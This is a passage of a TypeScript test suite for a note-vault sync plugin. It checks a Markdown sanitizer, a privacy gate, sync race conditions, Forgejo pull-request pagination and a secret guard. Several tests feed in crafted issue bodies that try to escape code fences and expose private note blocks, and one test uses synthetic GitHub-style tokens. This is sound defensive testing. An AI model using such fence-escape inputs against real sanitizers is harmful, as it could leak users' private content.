		expect(sanitizeUntrustedRemoteMarkdown(r134List).endsWith('\n```')).toBe(true);

		const r134Span = '[foo]: /url\n===\n<span>\n```\nlog';
		expect(sanitizeUntrustedRemoteMarkdown(r134Span).endsWith('\n```')).toBe(true);

		// End-to-end privacy gate check: user private block after any of R13-1..R13-4 stays stripped cleanly
		for (const body of [htmlBlockA, htmlBlockB, r131, r132, r133Unclosed, r133Closed, r134List, r134Span]) {
			const issue: RemoteIssue = {
				number: 130,
				title: 'R13 fence balance',
				body,
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/130',
				author: 'mallory',
				updatedAt: '2026-12-24T13:00:00Z',
			};
			const note = [
				formatIssueNoteMarkdown(issue, 'posido/vault'),
				'%%private',
				'R13_SECRET_TOKEN',
				'%%',
				'',
				'```js',
				'const x = 1;',
				'```',
				'',
			].join('\n');
			const gate = evaluatePrivacyGate('Notes/issue-130.md', note, DEFAULT_PRIVACY_GATE);
			expect(gate.allowed).toBe(true);
			expect(gate.strippedBlockCount).toBe(1);
			expect(gate.transformedContent).not.toContain('R13_SECRET_TOKEN');
		}
	});

	it('Round-14 R14-1..R14-3: keeps link-ref paragraphs open, closes unmatched list/quote containers on sibling items, and strips multi-line definitions', () => {
		// R14-1: complete link reference definition keeps paragraph open so `2. ``` ` cannot interrupt it
		const r141 = '[foo]: /url\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(r141)).toBe(r141);

		// R14-2 Scenario A: sibling ordered item `10.` needs 4 spaces, so 3-space fence escapes list and stays open until EOF
		const r142A = '9. a\n10. ```\n   ```\nbar';
		expect(sanitizeUntrustedRemoteMarkdown(r142A).endsWith('\n```')).toBe(true);

		// R14-2 Scenario B: normal numbered list with fenced code block on item 2 must not emit a spurious closer
		const r142B = '1. Install\n2. ```sh\n   npm i\n   ```';
		expect(sanitizeUntrustedRemoteMarkdown(r142B)).toBe(r142B);

		// R14-3: multi-line title and split label definitions do not enable `===` Setext heading
		const r143Title = '[foo]: /url "a\nb"\n===\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(r143Title)).toBe(r143Title);

		const r143Label = '[fo\no]: /url\n===\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(r143Label)).toBe(r143Label);

		// R14-3: backslash before space is not an ASCII-punctuation escape, so `[foo]: a\ b` is NOT a definition -> `===` IS Setext -> `2. ``` ` opens list fence
		const r143Space = '[foo]: a\\ b\n===\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(r143Space)).toBe(`${r143Space}\n   \`\`\``);

		// Additional CommonMark §4.3/§4.7 edge cases:
		// Title-rewind fallback leaves `"not title" extra` as paragraph text -> `===` IS Setext -> `2. ``` ` opens list fence
		const titleRewind = '[foo]: /url\n"not title" extra\n===\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(titleRewind)).toBe(`${titleRewind}\n   \`\`\``);

		// `--` and `-` after pure link-ref definition stay in paragraph (not thematic break); second `===` closes paragraph
		const twoDash = '[foo]: /url\n--\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(twoDash)).toBe(twoDash);
		const oneDash = '[foo]: /url\n-\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(oneDash)).toBe(oneDash);
		const doubleEq = '[foo]: /url\n===\n===\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(doubleEq)).toBe(`${doubleEq}\n   \`\`\``);

		// Post-quote ordered list `2.` closes the blockquote (CommonMark blocks.js container !== 'paragraph')
		const postQuoteList = '> a\n2. ```';
		expect(sanitizeUntrustedRemoteMarkdown(postQuoteList)).toBe(`${postQuoteList}\n   \`\`\``);

		// End-to-end privacy gate verification across every R14 payload: user private block after issue-end is always stripped
		for (const body of [r141, r142A, r142B, r143Title, r143Label, r143Space, titleRewind, twoDash, oneDash, doubleEq, postQuoteList]) {
			const issue: RemoteIssue = {
				number: 140,
				title: 'R14 CommonMark block alignment',
				body,
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/140',
				author: 'mallory',
				updatedAt: '2026-12-24T13:15:00Z',
			};
			const note = [
				formatIssueNoteMarkdown(issue, 'posido/vault'),
				'%%private',
				'R14_SECRET_TOKEN',
				'%%',
				'',
				'```js',
				'const ok = true;',
				'```',
				'',
			].join('\n');
			const gate = evaluatePrivacyGate('Notes/issue-140.md', note, DEFAULT_PRIVACY_GATE);
			expect(gate.allowed).toBe(true);
			expect(gate.strippedBlockCount).toBe(1);
			expect(gate.transformedContent).not.toContain('R14_SECRET_TOKEN');
		}

		// Linear-time stress check: 12,000 link reference definitions (< 200k cap) + Setext underlines complete in well under 1s
		const defs = Array.from({ length: 12000 }, (_, i) => `[r${i}]: /u`).join('\n');
		const stressInput = `${defs}\n===\n===\n`;
		const t0 = Date.now();
		const stressOut = sanitizeUntrustedRemoteMarkdown(stressInput);
		expect(Date.now() - t0).toBeLessThan(1000);
		expect(stressOut.endsWith('===\n')).toBe(true);
	});

	it('Round-15 R15-1..R15-3: preserves mid-sync issue edits, avoids overwriting Save-as-copy, and paginates Forgejo PR lookup', async () => {
		// R15-1: mid-sync user edits to an existing issue note survive remote issue updates, and deleted notes are not resurrected
		const vault = new MemoryVault();
		await vault.ensureFolder('Notes');
		const { mapping, target } = makeMapping();
		const issueFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
		await vault.ensureFolder(issueFolder);

		const initialIssue1: RemoteIssue = {
			number: 1,
			title: 'Track task',
			body: 'Old body',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/1',
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		};
		const initialIssue2: RemoteIssue = {
			number: 2,
			title: 'To delete',
			body: 'Old body 2',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/2',
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		};
		const path1 = `${issueFolder}/issue-1-track-task.md`;
		const path2 = `${issueFolder}/issue-2-to-delete.md`;
		await vault.writeBinary(path1, utf8ToBytes(formatIssueNoteMarkdown(initialIssue1, 'posido/vault')));
		await vault.writeBinary(path2, utf8ToBytes(formatIssueNoteMarkdown(initialIssue2, 'posido/vault')));

		const issueProvider = new MockProvider();
		issueProvider.listIssues = async () => {
			// Simulate user editing issue #1 and deleting issue #2 while remote API call is in flight
			const current1 = bytesToUtf8(await vault.readBinary(path1));
			await vault.writeBinary(path1, utf8ToBytes(`${current1}\nMID_SYNC_USER_EDIT\n`));
			await vault.trashFile(path2);
			return [
				{ ...initialIssue1, body: 'Updated remote body', updatedAt: '2026-12-24T12:00:00Z' },
				{ ...initialIssue2, body: 'Updated remote body 2', updatedAt: '2026-12-24T12:00:00Z' },
			];
		};

		const issueSyncRes = await syncRepositoryIssues({
			vault,
			provider: issueProvider,
			mapping,
			target,
			includeClosed: false,
		});
		expect(issueSyncRes.updatedLocal).toBe(1);
		const finalNote1 = bytesToUtf8(await vault.readBinary(path1));
		expect(finalNote1).toContain('Updated remote body');
		expect(finalNote1).toContain('MID_SYNC_USER_EDIT');
		expect(vault.fileExists(path2)).toBe(false);

		// R15-2: Save as copy picks a unique suffixed sibling instead of overwriting an edited copy
		const copyVault = new MemoryVault();
		await copyVault.ensureFolder('Notes');
		await copyVault.writeBinary('Notes/Doc.md', utf8ToBytes('Current note'));
		const copyProvider = new MockProvider();
		copyProvider.readFileAtCommit = () => Promise.resolve(utf8ToBytes('Historical revision text'));
		const data = createDefaultPersistedData();
		const engine = new GitWeaveSyncEngine({
			vault: copyVault,
			getPersistedData: () => data,
			savePersistedData: () => Promise.resolve(),
			getProvider: () => Promise.resolve(copyProvider),
			getE2eePassphrase: () => Promise.resolve(null),
			now: () => new Date('2026-12-24T13:30:00Z'),
		});
		const firstCopy = await engine.restoreNoteRevision(mapping, target, 'abc1234999', 'Notes/Doc.md', true);
		expect(firstCopy.targetPath).toBe('Notes/Doc (abc1234).md');
		await copyVault.writeBinary(firstCopy.targetPath, utf8ToBytes('User edited first copy'));

		const secondCopy = await engine.restoreNoteRevision(mapping, target, 'abc1234999', 'Notes/Doc.md', true);
		expect(secondCopy.targetPath).toBe('Notes/Doc (abc1234-2).md');
		expect(bytesToUtf8(await copyVault.readBinary(firstCopy.targetPath))).toBe('User edited first copy');
		expect(bytesToUtf8(await copyVault.readBinary(secondCopy.targetPath))).toBe('Historical revision text');

		// R15-3: Forgejo ensurePullRequest paginates past page 1 and updates existing draft PR instead of POSTing a duplicate
		const forgejoCalls: Array<{ method: string; url: string }> = [];
		const forgejo = new ForgejoProvider({
			apiBaseUrl: 'https://git.example.com/api/v1',
			token: 'tok',
			transport: (req: RequestUrlParam) => {
				forgejoCalls.push({ method: req.method ?? 'GET', url: req.url });
				if ((req.method ?? 'GET') === 'GET' && req.url.includes('/pulls?') && req.url.includes('page=1')) {
					const page1 = Array.from({ length: 50 }, (_, idx) => ({
						number: idx + 1,
						html_url: `https://git.example.com/posido/vault/pulls/${idx + 1}`,
						title: `Other PR ${idx + 1}`,
						head: { ref: `feature/other-${idx + 1}`, repo_id: 1 },
						base: { ref: 'main', repo_id: 1 },
					}));
					return Promise.resolve(jsonResponse(200, page1, { 'X-HasMore': 'true' }));
				}
				if ((req.method ?? 'GET') === 'GET' && req.url.includes('/pulls?') && req.url.includes('page=2')) {
					return Promise.resolve(
						jsonResponse(
							200,
							[
								{
									number: 99,
									html_url: 'https://git.example.com/posido/vault/pulls/99',
									title: 'Old draft',
									head: { ref: 'gitweave/sync/notes', repo_id: 1 },
									base: { ref: 'main', repo_id: 1 },
								},
							],
							{ 'X-HasMore': 'false' },
						),
					);
				}
				if (req.method === 'PATCH' && req.url.endsWith('/pulls/99')) {
					const body = parseJsonBody(req.body);
					return Promise.resolve(
						jsonResponse(200, {
							number: 99,
							html_url: 'https://git.example.com/posido/vault/pulls/99',
							title: typeof body.title === 'string' ? body.title : 'Updated draft',
							head: { ref: 'gitweave/sync/notes', repo_id: 1 },
							base: { ref: 'main', repo_id: 1 },
						}),
					);
				}
				return Promise.reject(new Error(`Unexpected Forgejo request: ${req.method} ${req.url}`));
			},
			sleep: noSleep,
		});

		const prRes = await forgejo.ensurePullRequest({
			owner: 'posido',
			repo: 'vault',
			headBranch: 'gitweave/sync/notes',
			baseBranch: 'main',
			title: 'Vault sync: Notes',
			body: 'Updated PR body',
		});
		expect(prRes.number).toBe(99);
		expect(prRes.created).toBe(false);
		expect(forgejoCalls.some((c) => c.method === 'POST')).toBe(false);
		expect(forgejoCalls.some((c) => c.method === 'PATCH' && c.url.endsWith('/pulls/99'))).toBe(true);
	});

	it('Round-16 R16-1..R16-5: guards pull writes after readBlob, preserves mid-sync issue_state edits, reports skipped notes & rollback failures, and avoids case-only new-note collisions', async () => {
		// R16-1: user edits a note while provider.readBlob is downloading -> post-download check skips overwrite cleanly
		const pullVault = new MemoryVault();
		await pullVault.ensureFolder('Notes');
		await pullVault.writeBinary('Notes/Live.md', utf8ToBytes('v1'));
		const pullProvider = new MockProvider();
		const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
		await pullProvider.seedRemoteFile('main', 'Live.md', 'v2-from-remote', 'remote-c2');
		const origReadBlob = pullProvider.readBlob.bind(pullProvider);
		pullProvider.readBlob = async (o, r, sha) => {
			// Simulate user editing the note while readBlob is in flight
			await pullVault.writeBinary('Notes/Live.md', utf8ToBytes('v1-edited-during-download'));
			return origReadBlob(o, r, sha);
		};
		const { mapping, target } = makeMapping();
		const pullData = createDefaultPersistedData();
		pullData.settings.mappings = [mapping];
		pullData.targetStates[target.id] = {
			targetId: target.id,
			lastCommitSha: 'base-0',
			lastSyncedAt: '2026-12-24T10:00:00Z',
			lastError: null,
			files: {
				'Live.md': {
					path: 'Live.md',
					localBlobSha: baseSha,
					remoteBlobSha: baseSha,
					baseBlobSha: baseSha,
					lastSyncedAt: '2026-12-24T10:00:00Z',
					encrypted: false,
				},
			},
		};
		const pullEngine = new GitWeaveSyncEngine({
			vault: pullVault,
			getPersistedData: () => pullData,
			savePersistedData: (next) => {
				Object.assign(pullData, next);
				return Promise.resolve();
			},
			getProvider: () => Promise.resolve(pullProvider),
			getE2eePassphrase: () => Promise.resolve(null),
			now: () => new Date('2026-12-24T13:45:00Z'),
		});
		const pullRes = await pullEngine.executeSync(mapping, target);
		expect(pullRes.appliedPulls).toBe(0);
		expect(bytesToUtf8(await pullVault.readBinary('Notes/Live.md'))).toBe('v1-edited-during-download');

		// R16-2, R16-4 & R16-5: mid-sync issue_state edit is preserved & counted in skipped; case-only mid-sync new file gets suffixed
		const issueVault = new MemoryVault();
		await issueVault.ensureFolder('Notes');
		const issueFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
		await issueVault.ensureFolder(issueFolder);
		const issue10: RemoteIssue = {
			number: 10,
			title: 'Original title',
			body: 'Body 10',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/10',
			author: 'posido',
			updatedAt: '2026-12-24T10:00:00Z',
		};
		const path10 = `${issueFolder}/issue-10-original-title.md`;
		await issueVault.writeBinary(path10, utf8ToBytes(formatIssueNoteMarkdown(issue10, 'posido/vault')));
		const issueProv = new MockProvider();
		issueProv.listIssues = async () => {
			// User changes issue_state to closed mid-sync AND creates a case-only colliding file for new issue #11
			const current10 = bytesToUtf8(await issueVault.readBinary(path10));
			await issueVault.writeBinary(path10, utf8ToBytes(current10.replace('issue_state: open', 'issue_state: closed')));
			await issueVault.writeBinary(`${issueFolder}/Issue-11-Brand-New.md`, utf8ToBytes('unrelated user note'));
			return [
				{ ...issue10, title: 'Renamed remotely', updatedAt: '2026-12-24T12:00:00Z' },
				{
					number: 11,
					title: 'Brand New',
					body: 'New issue body',
					state: 'open',
					labels: [],
					url: 'https://github.com/posido/vault/issues/11',
					author: 'posido',
					updatedAt: '2026-12-24T12:00:00Z',
				},
			];
		};
		const summary = await syncRepositoryIssues({
			vault: issueVault,
			provider: issueProv,
			mapping,
			target,
			includeClosed: false,
		});
		expect(summary.skipped).toBe(0);
		expect(summary.updatedLocal).toBe(1);
		expect(summary.imported).toBe(1);
		const updated10 = bytesToUtf8(await issueVault.readBinary(path10));
		expect(updated10).toContain('issue_state: closed');
		expect(updated10).toContain('issue_remote_state: open');
		expect(updated10).toContain('Renamed remotely');
		expect(bytesToUtf8(await issueVault.readBinary(`${issueFolder}/Issue-11-Brand-New.md`))).toBe(
			'unrelated user note',
		);
		expect(issueVault.fileExists(`${issueFolder}/issue-11-brand-new-2.md`)).toBe(true);

		// R16-3: failed automatic rollback logs error and includes rollback details + snapshot path in result.message
		let failRestore = false;
		const rbVaultClean = new MemoryVault();
		await rbVaultClean.ensureFolder('Notes');
		await rbVaultClean.writeBinary('Notes/Fail.md', utf8ToBytes('before'));
		const origRbRead = rbVaultClean.readBinary.bind(rbVaultClean);
		rbVaultClean.readBinary = (p) => {
			if (failRestore && p.includes(BACKUP_ROOT_DIR)) {
				return Promise.reject(new Error('Disk locked during rollback'));
			}
			return origRbRead(p);
		};
		const rbProvider = new MockProvider();
		await rbProvider.seedRemoteFile('main', 'Fail.md', 'after', 'remote-rb');
		const rbBaseSha = await gitBlobSha1Hex(utf8ToBytes('before'));
		rbProvider.readBlob = () => {
			failRestore = true;
			return Promise.reject(new Error('Simulated download error'));
		};
		const rbData = createDefaultPersistedData();
		rbData.settings.mappings = [mapping];
		rbData.targetStates[target.id] = {
			targetId: target.id,
			lastCommitSha: 'base-0',
			lastSyncedAt: '2026-12-24T10:00:00Z',
			lastError: null,
			files: {
				'Fail.md': {
					path: 'Fail.md',
					localBlobSha: rbBaseSha,
					remoteBlobSha: rbBaseSha,
					baseBlobSha: rbBaseSha,
					lastSyncedAt: '2026-12-24T10:00:00Z',
					encrypted: false,
				},
			},
		};
		const rbEngine = new GitWeaveSyncEngine({
			vault: rbVaultClean,
			getPersistedData: () => rbData,
			savePersistedData: (next) => {
				Object.assign(rbData, next);
				return Promise.resolve();
			},
			getProvider: () => Promise.resolve(rbProvider),
			getE2eePassphrase: () => Promise.resolve(null),
			now: () => new Date('2026-12-24T13:46:00Z'),
		});
		const rbRes = await rbEngine.executeSync(mapping, target);
		expect(rbRes.status).toBe('error');
		expect(rbRes.message).toContain('Simulated download error');
		expect(rbRes.message).toContain('Automatic rollback failed');
		expect(rbRes.message).toContain('Disk locked during rollback');
		expect(rbRes.message).toContain(BACKUP_ROOT_DIR);
		expect(
			rbData.recentLogs.some((l) => l.level === 'error' && l.message.includes('Restoring from')),
		).toBe(true);
	});

	it('Round-17 R17-1..R17-8: guards missing remote branches, binds conflict SHAs, guards mid-sync folder rename, preserves reverted issue_state, preserves settings during journal recovery, and scopes secret overrides', async () => {
		// R17-1: missing/404 remote branch aborts with REMOTE_BRANCH_MISSING across all 3 directions when history exists
		for (const direction of ['bidirectional', 'pull-only', 'push-only'] as const) {
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Keep.md', utf8ToBytes('local text'));
			const sha = await gitBlobSha1Hex(utf8ToBytes('local text'));
			const p = new MockProvider();
			p.branches.clear(); // Branch missing / 404 -> commitSha: null, entries: []
			const { mapping, target } = makeMapping({ direction });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'prev-commit-1',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'Keep.md': {
						path: 'Keep.md',
						localBlobSha: sha,
						remoteBlobSha: sha,
						baseBlobSha: sha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:00:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('aborted');
			expect(res.message).toContain('not found');
			expect(v.fileExists('Notes/Keep.md')).toBe(true);
			expect(p.commitCalls).toHaveLength(0);
		}

		// R17-1 control: brand-new empty repo with NO prior history still pushes initial files cleanly
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Init.md', utf8ToBytes('hello world'));
			const p = new MockProvider();
			p.branches.clear();
			const { mapping, target } = makeMapping({ direction: 'bidirectional' });
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:01:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.status).toBe('synced');
			expect(res.appliedPushes).toBe(1);
		}

		// R17-2: ConflictResolutionChoice bound to stale remoteBlobSha / localRawSha re-prompts instead of overwriting R2
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/Clash.md', utf8ToBytes('local edit'));
			const baseSha = await gitBlobSha1Hex(utf8ToBytes('base text'));
			const p = new MockProvider();
			p.blobs.set(baseSha, utf8ToBytes('base text'));
			await p.seedRemoteFile('main', 'Clash.md', 'remote R1', 'c-r1');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'base-0',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'Clash.md': {
						path: 'Clash.md',
						localBlobSha: baseSha,
						remoteBlobSha: baseSha,
						baseBlobSha: baseSha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:02:00Z'),
			});
			const first = await eng.executeSync(mapping, target);
			expect(first.status).toBe('needs-conflict-resolution');
			const item1 = first.conflictItems?.[0];
			expect(item1?.localRawSha).toBeTruthy();
			expect(item1?.remoteBlobSha).toBeTruthy();

			// Teammate pushes R2 while the conflict modal is open
			await p.seedRemoteFile('main', 'Clash.md', 'remote R2 from teammate', 'c-r2');
			const staleRetry = await eng.executeSync(mapping, target, {
				resolvedConflicts: {
					'Clash.md': {
						kind: 'use-local',
						expectedLocalRawSha: item1?.localRawSha,
						expectedRemoteBlobSha: item1?.remoteBlobSha,
					},
				},
			});
			expect(staleRetry.status).toBe('needs-conflict-resolution');
			expect(staleRetry.conflictItems?.[0]?.remoteText).toContain('remote R2 from teammate');
			expect(p.commitCalls).toHaveLength(0);

			// Fresh SHAs from R2 apply cleanly
			const item2 = staleRetry.conflictItems?.[0];
			const freshRetry = await eng.executeSync(mapping, target, {
				resolvedConflicts: {
					'Clash.md': {
						kind: 'use-local',
						expectedLocalRawSha: item2?.localRawSha,
						expectedRemoteBlobSha: item2?.remoteBlobSha,
					},
				},
			});
			expect(freshRetry.status).toBe('synced');
			expect(p.commitCalls).toHaveLength(1);
		}

		// R17-3: Renaming mapped folder mid-sync skips local writes instead of recreating old folder and tracking files there
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const p = new MockProvider();
			await p.seedRemoteFile('main', 'Incoming.md', 'remote note', 'c-in');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const origReadBlob = p.readBlob.bind(p);
			p.readBlob = async (o, r, sha) => {
				// Simulate user renaming Notes -> Work while remote file is downloading
				d.settings.mappings = [{ ...mapping, localFolder: 'Work' }];
				await v.ensureFolder('Work');
				return origReadBlob(o, r, sha);
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:03:00Z'),
			});
			const res = await eng.executeSync(mapping, target);
			expect(res.appliedPulls).toBe(0);
			expect(v.fileExists('Notes/Incoming.md')).toBe(false);
			expect(d.targetStates[target.id]?.files['Incoming.md']).toBeUndefined();
		}

		// R17-5: Reverting issue_state back to open while pushing closed preserves issue_state=open + issue_remote_state=closed so next sync reopens it
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const { mapping, target } = makeMapping();
			const folder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
			await v.ensureFolder(folder);
			const issue20: RemoteIssue = {
				number: 20,
				title: 'State revert test',
				body: 'Initial',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/20',
				author: 'posido',
				updatedAt: '2026-12-24T10:00:00Z',
			};
			const p20 = `${folder}/issue-20-state-revert-test.md`;
			const localClosing = formatIssueNoteMarkdown(issue20, 'posido/vault').replace(
				'issue_state: open',
				'issue_state: closed',
			);
			await v.writeBinary(p20, utf8ToBytes(localClosing));

			const prov = new MockProvider();
			prov.issues.set(20, issue20);
			const pushedStatesLog: Array<'open' | 'closed'> = [];
			prov.updateIssueState = async (_o, _r, num, st) => {
				pushedStatesLog.push(st);
				const updated: RemoteIssue = { ...issue20, number: num, state: st, updatedAt: '2026-12-24T14:04:00Z' };
				prov.issues.set(num, updated);
				if (st === 'closed') {
					// User reverts issue_state back to open before sync writes the note
					const cur = bytesToUtf8(await v.readBinary(p20));
					await v.writeBinary(p20, utf8ToBytes(cur.replace('issue_state: closed', 'issue_state: open')));
				}
				return updated;
			};

			const s1 = await syncRepositoryIssues({
				vault: v,
				provider: prov,
				mapping,
				target,
				includeClosed: false,
			});
			expect(s1.pushedStates).toBe(1);
			expect(s1.updatedLocal).toBe(1);
			expect(pushedStatesLog).toEqual(['closed']);
			const after1 = bytesToUtf8(await v.readBinary(p20));
			expect(after1).toContain('issue_state: open');
			expect(after1).toContain('issue_remote_state: closed');

			// Next sync (open-only listing!) detects open != closed and pushes 'open' to reopen remotely
			const s2 = await syncRepositoryIssues({
				vault: v,
				provider: prov,
				mapping,
				target,
				includeClosed: false,
			});
			expect(s2.pushedStates).toBe(1);
			expect(pushedStatesLog).toEqual(['closed', 'open']);
			expect(bytesToUtf8(await v.readBinary(p20))).toContain('issue_remote_state: open');
		}

		// R17-6: Settings changed during recoverPendingJournal snapshot restore are not overwritten
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/A.md', utf8ToBytes('v1'));
			const snapDir = await createPreApplySnapshot(v, 'run-r17-6', 'Notes', ['A.md'], '2026-12-24T14:00:00Z');
			const writtenSha = await gitBlobSha1Hex(utf8ToBytes('v2-partial'));
			await v.writeBinary('Notes/A.md', utf8ToBytes('v2-partial'));
			await recordSnapshotWrittenFile(v, snapDir, 'A.md', writtenSha);
			const { mapping, target } = makeMapping();
			let d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.activeJournal = {
				runId: 'run-r17-6',
				mappingId: mapping.id,
				targetId: target.id,
				phase: 'applying_local',
				startedAt: '2026-12-24T14:00:00Z',
				updatedAt: '2026-12-24T14:00:00Z',
				baseCommitSha: null,
				newCommitSha: null,
				snapshotDir: snapDir,
				plannedOperationCount: 1,
				error: null,
			};
			const origWrite = v.writeBinary.bind(v);
			v.writeBinary = async (path, bytes) => {
				// Simulate user immutably changing a setting (like main.ts updateSettings) while snapshot restore runs
				d = { ...d, settings: { ...d.settings, backupRetentionDays: 30 } };
				return origWrite(path, bytes);
			};
			let savedSnapshot = d;
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					savedSnapshot = next;
					d = next;
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(new MockProvider()),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:05:00Z'),
			});
			const rec = await eng.recoverPendingJournal();
			expect(rec?.restoredFiles).toBe(1);
			expect(savedSnapshot.activeJournal).toBeNull();
			expect(savedSnapshot.settings.backupRetentionDays).toBe(30);
		}

		// R17-8: Scoped approvedSecretFingerprints approves ONLY the exact inspected finding and blocks unseen/new secrets
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			const tokenA = `ghp_${'A1b2C3d4E5'.repeat(4)}`;
			const tokenB = `ghp_${'Z9y8X7w6V5'.repeat(4)}`;
			await v.writeBinary('Notes/Secret.md', utf8ToBytes(`token=${tokenA}\n`));
			const p = new MockProvider();
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T14:06:00Z'),
			});
			const blocked1 = await eng.executeSync(mapping, target);
			expect(blocked1.status).toBe('blocked-secret');
			const approved = new Set(
				blocked1.secretFindings.map((f) => f.fingerprint).filter((fp): fp is string => Boolean(fp)),
			);
			expect(approved.size).toBe(1);

			// Another tool adds tokenB to a second note while SecretGuardModal is open -> retry with approved MUST still block!
			await v.writeBinary('Notes/Sneaky.md', utf8ToBytes(`other=${tokenB}\n`));
			const blocked2 = await eng.executeSync(mapping, target, { approvedSecretFingerprints: approved });
			expect(blocked2.status).toBe('blocked-secret');
			expect(blocked2.secretFindings.some((f) => f.path === 'Sneaky.md')).toBe(true);
			expect(p.commitCalls).toHaveLength(0);

			// Removing Sneaky.md allows the exact approved finding in Secret.md to push cleanly
			await v.trashFile('Notes/Sneaky.md');
			const allowed = await eng.executeSync(mapping, target, { approvedSecretFingerprints: approved });
			expect(allowed.status).toBe('synced');
			expect(p.commitCalls).toHaveLength(1);
		}
	});

	it('Round-18 R18-1 & R18-2: preserves valid conflict choices when another conflict goes stale, and skips rollback/recovery when mapped folder is gone', async () => {
		// R18-1: two conflicting files A.md & B.md; A.md goes stale while B.md stays valid -> merging choices resolves both in one retry
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/A.md', utf8ToBytes('local A'));
			await v.writeBinary('Notes/B.md', utf8ToBytes('local B'));
			const baseASha = await gitBlobSha1Hex(utf8ToBytes('base A'));
			const baseBSha = await gitBlobSha1Hex(utf8ToBytes('base B'));
			const p = new MockProvider();
			p.blobs.set(baseASha, utf8ToBytes('base A'));
			p.blobs.set(baseBSha, utf8ToBytes('base B'));
			await p.seedRemoteFile('main', 'A.md', 'remote A1', 'c1');
			await p.seedRemoteFile('main', 'B.md', 'remote B1', 'c1');
			const { mapping, target } = makeMapping();
			const d = createDefaultPersistedData();
			d.settings.mappings = [mapping];
			d.targetStates[target.id] = {
				targetId: target.id,
				lastCommitSha: 'base-0',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'A.md': {
						path: 'A.md',
						localBlobSha: baseASha,
						remoteBlobSha: baseASha,
						baseBlobSha: baseASha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
					'B.md': {
						path: 'B.md',
						localBlobSha: baseBSha,
						remoteBlobSha: baseBSha,
						baseBlobSha: baseBSha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};
			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(p),
